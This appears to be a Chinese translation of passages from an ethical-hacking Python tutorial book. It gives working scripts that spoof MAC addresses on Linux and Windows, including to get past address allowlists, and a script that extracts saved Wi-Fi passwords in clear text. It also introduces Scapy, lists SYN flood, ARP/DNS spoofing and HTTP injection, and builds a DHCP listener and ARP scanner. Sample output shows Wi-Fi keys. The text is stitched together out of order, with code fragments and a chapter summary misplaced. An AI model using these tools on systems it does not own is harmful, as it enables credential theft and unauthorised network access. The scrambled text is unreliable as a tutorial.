- 尝试不同的图片和数据格式。
- 在视频而不是图片中编码大量数据（你可以使用 OpenCV 来做到这一点，因为视频只是照片的序列）。

### 更改你的 MAC 地址

MAC 地址是分配给连接到网络的任何设备中每个网络接口的唯一标识符。更改此地址有许多好处，包括防止 MAC 地址封锁；如果你的 MAC 地址在接入点上被封锁，你只需更改它即可继续使用该网络。此外，如果你以某种方式获得了允许地址的列表，你可以将你的 MAC 更改为这些地址之一，你将能够连接到网络。本节将教你如何在 Windows 和 Linux 环境中使用 Python 更改你的 MAC 地址。我们不需要安装任何东西，因为我们将使用 Python 中的 `subprocess 模块` 与 Linux 上的 `ifconfig` 命令以及 Windows 上的 `getmac`、`reg` 和 `wmic` 命令进行交互。

#### 在 Linux 上

打开一个新的 Python 文件并导入以下内容：

```python
import subprocess, string, random, re
```

我们可以选择随机生成一个新的 MAC 地址或将其更改为指定的地址。因此，让我们创建一个函数来生成并返回一个 MAC 地址：

```python
def get_random_mac_address():
    """Generate and return a MAC address in the format of Linux"""

    # get the hexdigits uppercased
    uppercased_hexdigits = "".join(set(string.hexdigits.upper()))

    # 2nd character must be 0, 2, 4, 6, 8, A, C, or E
    mac = ""
    for i in range(6):
```

```python
parser.add_argument("-b", "--n-bits", help="The number of least significant bits of the image to encode", type=int, default=2)

args = parser.parse_args()

if args.encode:
    # if the encode argument is specified
    if args.text:
        secret_data = args.text
    elif args.file:
        with open(args.file, "rb") as f:
            secret_data = f.read()
    input_image = args.encode
    # split the absolute path and the file
    path, file = os.path.split(input_image)
    # split the filename and the image extension
    filename, ext = file.split(".")
    output_image = os.path.join(path, f"{filename}_encoded.{ext}")
    # encode the data into the image
    encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
    # save the output image (encoded image)
    cv2.imwrite(output_image, encoded_image)
    print("[+] Saved encoded image.")

if args.decode:
    input_image = args.decode
    if args.file:
        # decode the secret data from the image and write it to file
        decoded_data = decode(input_image, n_bits=args.n_bits, in_bytes=True)
        with open(args.file, "wb") as f:
            f.write(decoded_data)
            print(f"[+] File decoded, {args.file} is saved successfully.")
    else:
        # decode the secret data from the image and print it in the console
        decoded_data = decode(input_image, n_bits=args.n_bits)
        print("[+] Decoded data:", decoded_data)
```

这里我们添加了五个要传递的参数：

- 如果我们想将文本编码到图片中，那么这就是我们传递的参数。
- 如果我们想编码文件而不是文本，我们传递此参数以及文件路径。
- 我们想要隐藏数据的图片。
- 我们想要从中提取数据的图片。
- 要使用的最低有效位数。如果你有较大的数据，请确保增加此参数。我不建议高于四，因为图片会看起来很糟糕，并且明显能看出图片有问题。

for j in range(2):
    if i == 0:
        mac += random.choice("02468ACE")
    else:
        mac += random.choice(uppercased_hexdigits)
    mac += ":"
return mac.strip(":")

我们使用 `string` 模块来获取 MAC 地址中使用的十六进制数字；我们移除了小写字符，并使用 `random` 模块从这些字符中进行采样。

接下来，让我们创建另一个函数，使用 `ifconfig` 命令获取我们 Linux 机器的当前 MAC 地址：

```python
def get_current_mac_address(iface):
    # use the ifconfig command to get the interface details, including the MAC address
    output = subprocess.check_output(f"ifconfig {iface}", shell=True).decode()
    return re.search(r"ether (.+)", output).group().split()[1].strip()
```

我们使用 `subprocess` 模块中的 `check_output()` 函数，该函数在默认 shell 上运行命令并返回命令输出。

MAC 地址位于 "ether" 这个词之后；我们使用 `re.search()` 方法来获取它。

现在我们有了工具函数，让我们创建用于更改 MAC 地址的核心函数：

```python
def change_mac_address(iface, new_mac_address):
    # disable the network interface
    subprocess.check_output(f"ifconfig {iface} down", shell=True)
    # change the MAC
    subprocess.check_output(f"ifconfig {iface} hw ether {new_mac_address}", shell=True)
    # enable the network interface again
    subprocess.check_output(f"ifconfig {iface} up", shell=True)
```

`change_mac_address()` 函数非常直接地接受网络接口和新的 MAC 地址作为参数，禁用接口，更改 MAC 地址，然后再次启用它。

现在我们有了所有部分，让我们使用 `argparse` 模块来封装我们的脚本：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Python Mac Changer on Linux")
    parser.add_argument("interface", help="The network interface name on Linux")
    parser.add_argument("-r", "--random", action="store_true", help="Whether to generate a random MAC address")
    parser.add_argument("-m", "--mac", help="The new MAC you want to change to")
    args = parser.parse_args()

    iface = args.interface

    if args.random:
        # if random parameter is set, generate a random MAC
        new_mac_address = get_random_mac_address()
    elif args.mac:
        # if mac is set, use it instead
        new_mac_address = args.mac

    # get the current MAC address
    old_mac_address = get_current_mac_address(iface)
    print("[*] Old MAC address:", old_mac_address)

    # change the MAC address
    change_mac_address(iface, new_mac_address)

    # check if it's really changed
    new_mac_address = get_current_mac_address(iface)
    print("[+] New MAC address:", new_mac_address)
```

我们总共有三个参数需要传递给这个脚本：你想要更改 MAC 地址的网络接口名称（你可以在 Linux 中使用 `ifconfig` 获取它），是否生成随机 MAC 地址而不是指定一个，以及你想要更改到的新 MAC 地址（不要与 `-r` 参数同时使用）。

在主代码中，我们使用 `get_current_mac_address()` 函数获取旧的 MAC 地址，更改 MAC 地址，然后再次运行 `get_current_mac_address()` 来检查是否已更改。以下是一次运行示例：

```
$ python mac_address_changer_linux.py wlano -r
```

我的接口名称是 `wlano`，我选择了 `-r` 来随机生成一个 MAC 地址。输出如下：

```
[*] Old MAC address: 84:76:04:07:40:59
[+] New MAC address: ee:52:93:6e:1c:f2
```

现在让我们更改为一个指定的 MAC 地址：

```
$ python mac_address_changer_linux.py wlano -m 00:FA:CE:DE:AD:00
```

```
[*] Old MAC address: ee:52:93:6e:1c:f2
[+] New MAC address: 00:fa:ce:de:ad:00
```

太棒了！更改已反映在机器上以及同一网络和路由器中的其他机器上。在下面的小节中，我们将为 Windows 机器编写更改 MAC 地址的代码。

#### 在 Windows 上

在 Windows 上，我们将使用三个主要命令，它们是：`getmac` 命令返回网络接口及其 MAC 地址和传输名称的列表；当接口未连接时，后者不会显示。`reg` 命令用于与 Windows 注册表交互。我们可以使用 `reg` 来达到相同的目的。然而，我更喜欢直接使用 `reg`。我们将使用 `netsh` 命令来禁用和启用网络适配器，以反映 MAC 地址的更改。

打开一个名为 `mac_address_changer_windows.py` 的新 Python 文件，并添加以下内容：

```python
import subprocess, string, random
import regex as re

# the registry path of network interfaces
network_interface_reg_path = r"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Class\{4d36e972-e325-11ce-bfc1-08002be10318}"
# the transport name regular expression, looks like {AF1B45DB-B5D4-46D0-B4EA-3E18FA49BF5F}
transport_name_regex = re.compile(r"(.+)")
# the MAC address regular expression
mac_address_regex = re.compile(r"([A-Z0-9]{2}[:-]){5}([A-Z0-9]{2})")
```

`network_interface_reg_path` 是注册表中网络接口详细信息所在的路径。我们使用 `transport_name_regex` 和 `mac_address_regex` 正则表达式，分别从 `getmac` 命令的输出中提取每个已连接适配器的传输名称和 MAC 地址。

接下来，让我们创建两个简单的函数，一个用于生成随机 MAC 地址（像之前一样，但使用 Windows 格式），另一个用于在用户指定时清理 MAC 地址：

```python
def get_random_mac_address():
    """Generate and return a MAC address in the format of WINDOWS"""
    # get the hexdigits uppercased
    uppercased_hexdigits = "".join(set(string.hexdigits.upper()))
    # 2nd character must be 2, 4, A, or E
    return random.choice(uppercased_hexdigits) + random.choice("24AE") + "".join(random.sample(uppercased_hexdigits, k=10))
```

```python
def clean_mac(mac):
    """Simple function to clean non hexadecimal characters from a MAC address
    mostly used to remove '-' and ':' from MAC address and also uppercase"""
    return "".join(c for c in mac if c in string.hexdigits).upper()
```

出于某种原因，在 Windows 10 上，只有 2、4、A 和 E 字符可以作为 MAC 地址的第二个字符。我尝试了其他偶数字符，但没有成功。下面是负责获取可用适配器 MAC 地址的函数：

```python
def get_connected_adapters_mac_address():
    # make a list to collect connected adapter's MAC addresses along with the transport name
    connected_adapters_mac = []
    # use the getmac command to extract
    for potential_mac in subprocess.check_output("getmac").decode().splitlines():
        # parse the MAC address from the line
        mac_address = mac_address_regex.search(potential_mac)
        # parse the transport name from the line
        transport_name = transport_name_regex.search(potential_mac)
        if mac_address and transport_name:
            # if a MAC and transport name are found, add them to our list
            connected_adapters_mac.append((mac_address.group(), transport_name.group()))
    return connected_adapters_mac
```

它使用 Windows 上的 `getmac` 命令，并返回一个包含 MAC 地址及其传输名称的列表。

当上述函数返回多个适配器时，我们需要提示用户选择要更改 MAC 地址的适配器。下面的函数执行此操作：

```python
def get_user_adapter_choice(connected_adapters_mac):
    # print the available adapters
    for i, option in enumerate(connected_adapters_mac):
        print(f"# {i}: {option[0]}, {option[1]}")

    if len(connected_adapters_mac) <= 1:
        # when there is only one adapter, choose it immediately
        return connected_adapters_mac[0]

    # prompt the user to choose a network adapter index
    try:
        choice = int(input("Please choose the interface you want to change the MAC address:"))
        # return the target chosen adapter's MAC and transport name
        # that we'll use later to search for our adapter
        # using the reg QUERY command
```

```markdown
return connected_adapters_mac[choice]

except:
    # 如果出于任何原因出现错误，只需退出脚本
    print("Not a valid choice, quitting...")
    exit()

现在让我们编写一个函数，根据从 getmac 命令中提取的适配器传输名称，更改其 MAC 地址：

def change_mac_address(adapter_transport_name, new_mac_address):
    # 使用 reg QUERY 命令从注册表中获取可用的适配器
    output = subprocess.check_output(f"reg QUERY {network_interface_reg_path.replace('\\', '\\\\')}").decode()

    for interface in re.findall(rf"{network_interface_reg_path}\\\d+", output):
        # 获取适配器索引
        adapter_index = int(interface.split("\\")[-1])
        interface_content = subprocess.check_output(f"reg QUERY {interface.strip()}").decode()

        if adapter_transport_name in interface_content:
            # 如果在 reg QUERY 命令的输出中找到了该适配器的传输名称
            # 那么这就是我们正在寻找的适配器
            # 使用 reg ADD 命令更改 MAC 地址
            changing_mac_output = subprocess.check_output(f"reg add {interface} /v NetworkAddress /d {new_mac_address} /f").decode()
            # 打印命令输出
            print(changing_mac_output)
            # 任务完成，跳出循环
            break

    # 返回已更改 MAC 地址的适配器的索引
    return adapter_index

`change_mac_address()` 函数在 Windows 上使用 `reg QUERY` 命令查询脚本开头指定的 `network_interface_reg_path`，它将返回所有可用适配器的列表，我们通过其传输名称来区分目标适配器。

找到目标网络接口后，我们使用 `reg add` 命令在注册表中添加一个新的 `NetworkAddress` 条目，指定新的 MAC 地址。该函数还返回适配器索引，这在后面的 `wmic` 命令中会用到。

当然，添加新的注册表条目后，MAC 地址的更改不会立即生效。我们需要禁用适配器并重新启用它。下面的函数用于完成此操作：

def disable_adapter(adapter_index):
    # 使用 wmic 命令禁用我们的适配器，以便 MAC 地址更改生效
    disable_output = subprocess.check_output(f"wmic path win32_networkadapter where index={adapter_index} call disable").decode()
    return disable_output

def enable_adapter(adapter_index):
    # 使用 wmic 命令启用我们的适配器，以便 MAC 地址更改生效
    enable_output = subprocess.check_output(f"wmic path win32_networkadapter where index={adapter_index} call enable").decode()
    return enable_output

适配器系统编号是 `wmic` 命令所需的，幸运的是，我们从之前的 `change_mac_address()` 函数中得到了它。
大功告成！让我们编写主代码：

if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Python Windows MAC changer")
    parser.add_argument("-r", "--random", action="store_true", help="Whether to generate a random MAC address")
    parser.add_argument("-m", "--mac", help="The new MAC you want to change to")
    args = parser.parse_args()

    if args.random:
        # 如果设置了 random 参数，则生成一个随机 MAC
        new_mac_address = get_random_mac_address()
    elif args.mac:
        # 如果设置了 mac 参数，则在清理后使用它
        new_mac_address = clean_mac(args.mac)

    connected_adapters_mac = get_connected_adapters_mac_address()
    old_mac_address, target_transport_name = get_user_adapter_choice(connected_adapters_mac)
    print("[*] Old MAC address:", old_mac_address)
    adapter_index = change_mac_address(target_transport_name, new_mac_address)
    print("[+] Changed to:", new_mac_address)
    disable_adapter(adapter_index)
    print("[+] Adapter is disabled")
    enable_adapter(adapter_index)
    print("[+] Adapter is enabled again")

由于网络接口选择是在运行脚本后提示的（当检测到两个或更多接口时），我们无需添加接口参数。
主代码很简单：
我们使用 `get_connected_adapters_mac_address()` 函数获取所有已连接的适配器。
我们从用户那里获取输入，指定要更改哪个适配器。
我们使用 `change_mac_address()` 函数，根据给定的适配器传输名称更改其 MAC 地址。
我们分别使用 `disable_adapter()` 和 `enable_adapter()` 来禁用和启用适配器，以便 MAC 地址更改生效。
好了，我们完成了这个脚本。在尝试之前，你必须确保以管理员身份运行它。我已将脚本命名为 `mac_address_changer_windows.py`：

$ python mac_address_changer_windows.py --help
usage: mac_address_changer_windows.py [-h] [-r] [-m MAC]
Python Windows MAC changer
optional arguments:
  -h, --help            show this help message and exit
  -r, --random          Whether to generate a random MAC address
  -m MAC, --mac MAC     The new MAC you want to change to

让我们尝试一个随机 MAC：

$ python mac_address_changer_windows.py --random
#0: EE-9C-BC-AA-AA-AA, {0104C4B7-C06C-4062-AC09-9F9B977F2A55}
#1: 02-00-4C-4F-4F-50, {DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
Please choose the interface you want to change the MAC address:0
[*] Old MAC address: EE-9C-BC-AA-AA-AA
The operation completed successfully.
[+] Changed to: 5A8602E9CF3D
[+] Adapter is disabled
[+] Adapter is enabled again

我被提示选择适配器，我选择了第一个，MAC 地址被更改为一个随机 MAC 地址。让我们用 `getmac` 命令确认：

$ getmac
Physical Address    Transport Name
==================  ===========================
5A-86-02-E9-CF-3D   \Device\Tcpip_{0104C4B7-C06C-4062-AC09-9F9B977F2A55}
02-00-4C-4F-4F-50   \Device\Tcpip_{DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}

操作确实成功了！让我们尝试一个指定的 MAC：

$ python mac_address_changer_windows.py -m EE:DE:AD:BE:EF:EE
#0: 5A-86-02-E9-CF-3D, {0104C4B7-C06C-4062-AC09-9F9B977F2A55}
#1: 02-00-4C-4F-4F-50, {DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
Please choose the interface you want to change the MAC address:0
[*] Old MAC address: 5A-86-02-E9-CF-3D
The operation completed successfully.
[+] Changed to: EEDEADBEEFEE
[+] Adapter is disabled
[+] Adapter is enabled again

太棒了！在本节中，你学习了如何在任何 Linux 或 Windows 机器上制作一个 MAC 地址更改器。
如果你的 Linux 机器上没有安装 `ifconfig` 命令，你必须通过在 Debian/Ubuntu 上使用 `apt install net-tools` 或在 Fedora/CentOS 上使用 `yum install net-tools` 来安装它。

### 提取已保存的 Wi-Fi 密码

你可能已经知道，Wi-Fi 用于连接不同位置的多个网络。你的机器肯定有一种方式来存储 Wi-Fi 密码，这样下次连接时，你就不必重新输入它了。本节将教你如何制作一个快速的 Python 脚本，用于在 Windows 或基于 Unix 的机器（如 Linux）上提取已保存的 Wi-Fi 密码。我们不需要安装任何第三方库，因为我们将通过交互方式使用 Windows 中的 `netsh` 命令和基于 Unix 系统（如 Linux）中的 NetworkManager 文件夹。与更改 MAC 地址的代码不同，我们将创建一个单一的脚本来处理不同环境的不同代码，因此如果你使用的是任何平台，它都将自动检测并相应地打印出已保存的密码。

我将 Python 文件命名为 `extract_wifi_passwords.py`。

导入库：

import subprocess, os, re, configparser
from collections import namedtuple

#### 在 Windows 上

在 Windows 上，要获取所有 Wi-Fi 名称（ssids），我们使用 `netsh wlan show profiles` 命令；下面的函数使用 `subprocess` 模块调用该命令并将其解析到 Python 中：

def get_windows_saved_ssids():
    """Returns a list of saved SSIDs in a Windows machine using netsh command"""
    # 获取电脑中所有已保存的配置文件
    output = subprocess.check_output("netsh wlan show profiles").decode()
    ssids = []
    profiles = re.findall(r"All User Profile\s(.*)", output)
    for profile in profiles:
```## 第五章：使用 Scapy 进行数据包操作

#### 简介

Scapy 是一个用于计算机网络的数据包操作工具；它用 Python 编写，可以通过一个简洁的 API 在 Python 中伪造、解码、发送和捕获网络数据包。它是一个功能强大的交互式数据包操作程序。它可以替代大多数经典的网络工具，例如 hping、arpspoof、arping，甚至可以替代 Nmap、tcpdump 和 tshark 的大部分功能。它还能完成这些工具无法完成的任务。在本章中，我们将构建大量使用 Scapy 的有趣 Python 脚本：

-   DHCP：我们将构建一个 Python 脚本，用于查找 DNS 请求数据包并将其打印到控制台。由于大多数网络都启用了 DHCP，你将能够捕获最近连接到你网络的任何设备的重要信息。
-   网络：一个简单的网络扫描器，使用 ARP 请求来发现同一网络中的已连接设备。
-   Wi-Fi：我们将构建一个使用 Scapy 扫描附近 Wi-Fi 的工具。
-   SYN 洪泛攻击：最常见的拒绝服务攻击之一，我们将编写一个实现此攻击的脚本。
-   创建虚假接入点：我们将构建一个脚本，持续发送 802.11 信标帧，以伪造附近的虚假接入点。
-   强制设备断开连接：与信标帧类似，我们编写一个 Python 代码，可以在空中发送 802.11 去认证帧。
-   ARP 欺骗：你将学习如何伪造恶意 ARP 数据包并将其发送到网络中，以实现中间人攻击。
-   检测 ARP 欺骗：一个用于检测恶意 ARP 回复并在发生时警告用户的 Python 脚本。
-   DNS：在使用 ARP 欺骗成为中间人之后，你可以实时修改受害者的数据包。在这个脚本中，我们将针对 DNS 响应数据包，并将响应域名更改为一个修改过的域名，从而将目标用户重定向到恶意网站。
-   嗅探 HTTP：成为中间人的另一个用例是，你可以嗅探许多包含有用信息的数据包，例如 HTTP 数据。
-   向 HTTP 注入代码：与其仅仅查看数据包，为什么不修改它们，并在用户访问的网站上包含恶意的 Javascript、HTML 或 CSS 代码呢？
-   高级网络扫描：最后，我们构建一个高级网络扫描器，它在大多数网络环境中都具有鲁棒性；我们捆绑了一系列扫描器，例如被动监控、ARP 扫描、UDP 扫描和 ICMP 扫描。我们甚至在其中包含了 DHCP 监听器。除此之外，你将能够编写超过 500 行的 Python 代码，并学到很多关于 Python 类、IP 地址、线程等方面的知识。

本章的大部分代码在 Windows 上无法运行，尤其是在需要监听模式的情况下。因此，我强烈建议

### 章节总结

在本章中，我们展示了如何使用 Python 进行数字取证调查。我们从 PDF 文档、视频、音频和图像中提取了元数据。接下来，我们构建了 Python 脚本，从 Chrome 浏览器中提取密码和 Cookie。之后，我们创建了一个 Python 程序，可以在两种环境（Windows 和基于 Unix 的系统）中更改你的 MAC 地址。最后，我们了解了如何使用 Python 提取已保存的 Wi-Fi 密码。

### 运行脚本：

```
python get_wifi_passwords.py
```

以下是在我的 Windows 机器上的输出：

| SSID | 加密方式 | 密钥 |
| :--- | :--- | :--- |
| OPPO F9 | CCMP/GCMP | 0120123489@ |
| Access Point | CCMP/GCMP | super123 |
| HUAWEI P3o | CCMP/GCMP | 00055511 |
| HOTEL VINCCI MARILLIA | CCMP | 01012019 |
| nadj | CCMP/GCMP | burger010 |
| AndroidAP | CCMP/GCMP | 185338019mbs |
| Point | CCMP/GCMP | super123 |

以下是在我的 Linux 机器上的输出：

| SSID | 认证密钥管理 | 预共享密钥 |
| :--- | :--- | :--- |
| KNDOMA | open wpa-psk | 5060012009690 |
| TP-LINK_C4973F | None None | None |
| None | None None | None |
| Point | open wpa-psk | super123 |

好了，本节内容到此结束。我相信这是一段有用的代码，可以帮助你快速获取你机器或任何你有权访问的机器上已保存的 Wi-Fi 密码。

#### 在基于 Unix 的系统上

这些系统有所不同；在 `/etc/NetworkManager/system-connections/` 目录中，所有以前连接过的网络都以 INI 文件的形式存放在这里。我们只需读取这些文件并以可读格式打印它们：

```python
def get_linux_saved_wifi_passwords(verbose=1):
    """Extracts saved Wi-Fi passwords saved in a Linux machine,
    this function extracts data in the `/etc/NetworkManager/system-connections/` directory
    Args: verbose (int, optional): whether to print saved profiles
    real-time. Defaults to 1.
    Returns: [list]: list of extracted profiles, a profile has the
    fields ["ssid", "auth-alg", "key-mgmt", "psk"]"""

    network_connections_path = "/etc/NetworkManager/system-connections/"
    fields = ["ssid", "auth-alg", "key-mgmt", "psk"]
    Profile = namedtuple("Profile", [f.replace("-", "_") for f in fields])

    profiles = []

    for file in os.listdir(network_connections_path):
        data = {k.replace("-", "_"): None for k in fields}
        
        config = configparser.ConfigParser()
        config.read(os.path.join(network_connections_path, file))
        
        for _, section in config.items():
            for k, v in section.items():
                if k in fields:
                    data[k.replace("-", "_")] = v
        
        profile = Profile(**data)
        
        if verbose >= 1:
            print_linux_profile(profile)
        
        profiles.append(profile)
    
    return profiles
```

如前所述，我们使用 `os.listdir()` 函数列出该目录中的所有文件。然后我们使用 `configparser` 读取 INI 文件并遍历其条目。如果我们找到了感兴趣的字段，就简单地将它们包含在我们的数据中。
还有其他信息，但我们只关注 ssid、auth-alg、key-mgmt 和 psk（密码）。接下来，让我们现在调用这个函数：

```python
def print_linux_profile(profile):
    """Prints a single profile on Linux"""
    print(f"{str(profile.ssid):25}{str(profile.auth_alg):5}{str(profile.key_mgmt):10}{str(profile.psk):50}")

def print_linux_profiles(verbose):
    """Prints all extracted SSIDs along with Key (PSK) on Linux"""
    print("SSID                      AUTH KEY-MGMT  PSK")
    get_linux_saved_wifi_passwords(verbose)
```

#### 整合代码并运行

最后，让我们创建一个函数，根据我们的操作系统调用 `print_linux_profiles()` 或 `print_windows_profiles()`：

```python
def print_profiles(verbose=1):
    if os.name == "nt":
        print_windows_profiles(verbose)
    elif os.name == "posix":
        print_linux_profiles(verbose)
    else:
        raise NotImplemented("Code only works for either Linux or Windows")

if __name__ == "__main__":
    print_profiles()
```

我们使用正则表达式来查找网络配置文件。接下来，我们可以使用 `show profile [ssid] key=clear` 来获取该网络的密码：

```python
def get_windows_saved_wifi_passwords(verbose=1):
    """Extracts saved Wi-Fi passwords saved in a Windows machine,
    this function extracts data using netsh
    command in Windows
    Args:
        verbose (int, optional): whether to print saved profiles
        real-time. Defaults to 1.
    Returns:
        [list]: list of extracted profiles, a profile has the fields
        ["ssid", "ciphers", "key"]"""

    ssids = get_windows_saved_ssids()
    Profile = namedtuple("Profile", ["ssid", "ciphers", "key"])
    profiles = []

    for ssid in ssids:
        ssid_details = subprocess.check_output(f'netsh wlan show profile "{ssid}" key=clear').decode()
        
        # get the ciphers
        ciphers = re.findall(r"Cipher\s(.*)", ssid_details)
        # clear spaces and colon
        ciphers = "/".join([c.strip().strip(":").strip() for c in ciphers])
        
        # get the Wi-Fi password
        key = re.findall(r"Key Content\s(.*)", ssid_details)
        # clear spaces and colon
        try:
            key = key[0].strip().strip(":").strip()
        except IndexError:
            key = "None"
        
        profile = Profile(ssid=ssid, ciphers=ciphers, key=key)
        
        if verbose >= 1:
            print_windows_profile(profile)
        
        profiles.append(profile)
    
    return profiles
```

首先，我们调用 `get_windows_saved_ssids()` 来获取我们之前连接过的所有 SSID；然后我们初始化我们的 `namedtuple` 以包含 ssid、ciphers 和 key。
我们对提取的每个 SSID 调用 `show profile [ssid] key=clear`，使用 `re.findall()` 解析加密方式和密钥（密码），然后使用简单的 `print_windows_profile()` 函数打印它：

```python
def print_windows_profile(profile):
    """Prints a single profile on Windows"""
    print(f"{profile.ssid:25}{profile.ciphers:15}{profile.key:50}")

def print_windows_profiles(verbose):
    """Prints all extracted SSIDs along with Key on Windows"""
    print("SSID         CIPHER(S)         KEY")
    get_windows_saved_wifi_passwords(verbose)
```

因此，`print_windows_profiles()` 打印所有 SSID 以及加密方式和密钥（密码）。

```python
# for each SSID, remove spaces and colon
ssid = profile.strip().strip(":").strip()
# add to the list
ssids.append(ssid)
return ssids
```

你可以在基于Unix的系统上运行；Ubuntu是一个不错的选择。不过，Kali Linux是最佳选择，因为许多我们需要的工具已经预装。我本人也使用Kali Linux运行脚本，所以你会得到与我相似的输出。
在开始之前，你必须安装Scapy。如果你已经安装了它（可以通过在Python中导入来测试），那么请直接跳过下一节。

### 安装 Scapy

Scapy原生运行在Linux和大多数Unix系统上，无需libpcap库，但建议你安装它。值得注意的是，相同的代码库适用于Python 2和Python 3版本，但你不应该使用Python 2。

#### 在 Windows 上

安装了Python 3之后，你需要安装[Npcap](https://npcap.com/)，这是Nmap项目的Windows网络数据包操作库。它基于已过时的WinPcap库，但在速度、可移植性、安全性和效率方面有了许多重大改进。
要安装它，请访问[此页面](https://npcap.com/#download)并选择Npcap安装程序，如下图所示：

![](img/34289ac1ca48c20ab28889d99565e5a4_337_0.png)

下载安装程序后，点击它并只需点击“我同意”，然后“安装”，就可以继续了。
既然我们已经安装了Npcap，安装Scapy就非常直接了。你可以使用命令行中的以下命令来完成：

```
$ pip install scapy
```

此后，你应该已经成功在Windows机器上安装了Scapy。

#### 在 Linux 上

在Linux上，确保你的机器上安装了tcpdump，Debian/Ubuntu系统：

```
$ apt update
```

```
$ apt install tcpdump
```

Fedora/CentOS系统：

```
$ yum install tcpdump
```

之后，你可以通过pip安装Scapy：

```
$ pip install scapy
```

或者使用apt/yum：

```
$ apt install python-scapy
```

同样，如果你使用的是Kali，那么Python 3中应该已经预装了Scapy。

#### 在 macOS 上

你需要安装libpcap：

```
$ brew update
$ brew install libpcap
```

然后，通过pip安装Scapy：

```
$ pip install scapy
```

### DHCP 监听器

#### 简介

动态主机配置协议（DHCP）是一种网络协议，它允许连接到网络的客户端从DHCP服务器获取TCP/IP配置信息（例如私有IP地址）。

DHCP服务器（可以是接入点、路由器或在服务器上配置）动态地将IP地址和其他配置参数分配给网络上连接的每个设备。

DHCP协议使用用户数据报协议（UDP）在服务器和客户端之间通信。它通过两个端口号实现：服务器使用UDP端口67，客户端使用UDP端口68。

在本节中，我们将使用Python中的Scapy库制作一个简单的DHCP监听器。换句话说，我们将能够监听网络中的DHCP数据包，并在任何设备连接到我们所在的网络时提取有价值的信息。要开始，当然，我们需要安装Scapy：

```
$ pip install scapy
```

#### 查找 DHCP 数据包

如果你熟悉Scapy，可能已经知道Scapy中的`sniff()`函数，它负责嗅探任何可以被监控的数据包类型。幸运的是，为了移除我们不感兴趣的其他数据包，我们只需在`sniff()`函数中使用`filter`参数：

```
from scapy.all import *
import time
def listen_dhcp():
```

```
# 使用过滤选项确保是DHCP数据包
sniff(prn=print_packet, filter='udp and (port 67 or port 68)')
```

在`listen_dhcp()`函数中，我们调用`sniff()`函数并传递`print_packet()`函数，该函数将被定义为当嗅探到并匹配过滤器的数据包被捕获时执行的回调。

我们匹配属性中包含端口67或68的UDP数据包，以此过滤DHCP。

现在让我们定义`print_packet()`函数：

```
def print_packet(packet):
```

```
# 初始化这些变量，最初设为None

target_mac , requested_ip , hostname , vendor_id  = [ None ] * 4

# 获取请求者的MAC地址

if  packet .haslayer(Ether):

target_mac  = packet .getlayer(Ether).src

# 获取DHCP选项

dhcp_options  = packet [DHCP].options

for  item  in  dhcp_options :

try :

label , value  = item

except  ValueError :
continue

if label == 'requested_addr' :

# 获取请求的IP

requested_ip = value

elif label == 'hostname' :

# 获取设备的主机名

hostname = value .decode()

elif label == 'vendor_class_id' :

# 获取供应商ID

vendor_id = value .decode()

if target_mac and vendor_id and hostname and requested_ip :

# 如果所有变量都不是None，则打印设备详情
```

```
time_now = time . strftime ( "[%Y-%m-%d %H:%M:%S]" )

print ( f " { time_now } : { target_mac } - { hostname } / { vendor_id } requested { requested_ip } " )
```

首先，我们从Ether数据包层的src属性中提取MAC地址。
其次，如果数据包中包含DHCP选项，我们遍历它们并提取`requested_addr`（请求的IP地址）、`hostname`（请求者的主机名）和`vendor_class_id`（DHCP供应商客户端ID）。
之后，我们获取当前时间并打印详情。

开始嗅探：

```
if __name__ == "__main__" :
listen_dhcp ()
```

#### 运行脚本

运行脚本之前，确保你为了测试目的已连接到你的网络，然后用另一台设备连接到网络并查看输出。以下是我尝试连接三台不同设备时的结果：

```
[2022-04-05 09:42:07] : d8:12:65:be:88:af - DESKTOP-PSU2DCJ / MSFT 5.0 requested 192.168.43.124
[2022-04-05 09:42:24] : 1c:b7:96:ab:ec:f0 - HUAWEI_P30-9e8b07efe8a355 / HUAWEI:android:ELE requested 192.168.43.4
[2022-04-05 09:58:29] : 48:13:7e:fe:a5:e3 - android-a5c29949fa129cde / dhcpcd-5.5.6 requested 192.168.43.66
```

很棒！现在你有了一个用Python编写的快速DHCP监听器，你可以扩展它，我建议你在`print_packet()`函数中打印`dhcp_options`变量，以查看该对象是什么样子。

### 网络扫描器

#### 简介

网络扫描器对于网络管理员和渗透测试人员至关重要。它允许用户映射网络以找到连接到同一网络的设备。在本节中，我们将使用Scapy库构建一个简单的网络扫描器，在本章后面，我们将添加更多功能和代码以制作一个高级网络扫描器。有许多方法可以扫描单个网络中的计算机，但我们将使用一种流行的方法：ARP请求。下图展示了网络中的一个ARP请求：

![](img/34289ac1ca48c20ab28889d99565e5a4_349_0.png)

网络扫描器将发送一个ARP请求，表明谁拥有特定的IP地址，比如192.168.1.1。该IP地址的所有者（目标）将自动响应，说他们就是192.168.1.1；在该响应中，MAC地址也将包含在数据包中：

![](img/34289ac1ca48c20ab28889d99565e5a4_350_0.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_350_1.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_350_2.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_350_3.png)

![](img/34289ac1ca48c20ab28889d99565e5a4_350_4.png)

此方法允许我们在发送广播数据包（向网络中的所有设备发送数据包）时，成功地同时检索所有网络用户的IP和MAC地址。

#### 编写代码

现在让我们编码：

```
from scapy.all import ARP, Ether, srp
target_ip = "192.168.1.1/24"
# 目标的IP地址
# 创建ARP数据包
arp = ARP( pdst = target_ip )
# 创建Ether广播数据包
# ff:ff:ff:ff:ff:ff MAC地址表示广播
ether = Ether( dst = "ff:ff:ff:ff:ff:ff" )
# 将它们堆叠
packet = ether / arp
```

如果你不熟悉IP地址后的表示法`/24`或`/16`，它基本上是一个IP范围。例如，192.168.1.1/24是192.168.1.0到192.168.1.255的范围；数字24表示IP地址的前24位用于网络部分，剩下的8位（IPv4地址的总位数为32位）用于主机部分。主机部分占8位意味着我们有256个主机IP地址。它被称为CIDR表示法。阅读[这篇维基百科文章](https://en.wikipedia.org/wiki/Classless_Inter-Domain_Routing)获取更多信息。
